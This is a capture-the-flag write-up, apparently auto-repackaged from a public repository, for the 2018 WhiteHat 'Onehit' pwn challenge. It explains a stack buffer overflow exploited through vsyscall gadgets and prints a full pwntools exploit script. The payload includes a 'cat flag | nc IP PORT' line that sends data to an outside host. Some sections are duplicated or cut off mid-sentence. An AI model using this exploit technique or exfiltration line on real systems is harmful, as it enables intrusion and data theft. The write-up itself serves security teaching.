# Write up for "Onehit" challenge - pwn 03

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E5C6F2FA73E12119`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/whitehat-grandprix-2018/pwn03_onehit.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/pwn03_onehit.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018
**Difficulty:** 

## Description

So, first thing we did was to open up the binary in IDA, we quickly noticed that there a function called Echo() that calls read() with an un-initialized value as the count (amount of bytes to read). This leads to a stack-based buffer overflow!

## Concept

So, first thing we did was to open up the binary in IDA, we quickly noticed that there a function called Echo() that calls read() with an un-initialized value as the count (amount of bytes to read). This leads to a stack-based buffer overflow!

## Objective

Reproduce the documented solution for Write up for "Onehit" challenge - pwn 03 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Stack Overflow --> Code Execution ?
- The vsyscall trick
- Exploit Code

## Tools

netcat, python, pwntools

## Phases

### analysis: Stack Overflow --> Code Execution ?

So, after finding the bug, we also noticed there were no leaks whatsoever. After getting stuck for a while, we remembered a trick that used vsyscall for gadgets! For those of you who don't know, vsyscall is always mapped to the same address. The binary was running a "custom" libc, that had an additional gadget that basically did: At the moment that we control the return-address, rdi points to somewhere inside our input. It is important to state that before we overwrite the return address, there

**Expected:** add rdi, 127
jmp system

### analysis: The vsyscall trick

So, you must be wondering "What vsyscall trick is he talking about...?" -- So there it is! As the libc was patched, and added an extra, super-useful gadget, we had to use that gadget in order to get a shell. After debugging a bit, we ntoiced that in offset 30 QWORDs (30 * 8 bytes) from the return address (including the return-address), there was a libc address in the stack. Using the fact that vsyscall is always mapped to the same address, we can use some of it's gadgets! We can't just jump into

**Expected:** 0xffffffffff600400:    mov    rax,0xc9
   0xffffffffff600407:    syscall
   0xffffffffff600409:    ret

### exploitation: Exploit Code

Note: this exploit works with a statistical factor* The flag was: <REDACTED_FLAG>

```python
import hashlib
import os
import time

def solve(pre, sice):
    for i in range(0x100000):
        if hashlib.sha512( pre + str(i)).hexdigest().startswith(sice):
            return i
    return -1

from pwn import *

proc = remote("pwn03.grandprix.whitehatvn.com", 2023)

proc.recvuntil("sha512(\"")
pre = proc.recvuntil('"').strip('"')
proc.recvuntil("0x")
pow_chall = proc.recvuntil("...").strip("...").strip("0x")
solution = solve(pre, pow_chall)
proc.recvuntil(" =")
proc.sendline(str(solution) + "\x00" + "A"*(77-len(str(solution))-1))

proc.recvuntil("al?")
proc.send("N0")

proc.recvuntil("/sh")
proc.sendline("1")

# an address that exists: 0x7ffff7a05b97 an address we need 0x7ffff7a3343e
vsyscall = p64(0xffffffffff600400)
count = 30

send_flag = 'cat flag | nc IP PORT\x00' # we censored our IP and PORT

leftover = (232-143-len(send_flag))
proc.send(cyclic(143) +send_flag+ 'A'*leftover+vsyscall*count + '\x3a\x34\xa3') # RIP control :P
proc.interactive()
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/whitehat-grandprix-2018/pwn03_onehit.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/pwn03_onehit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
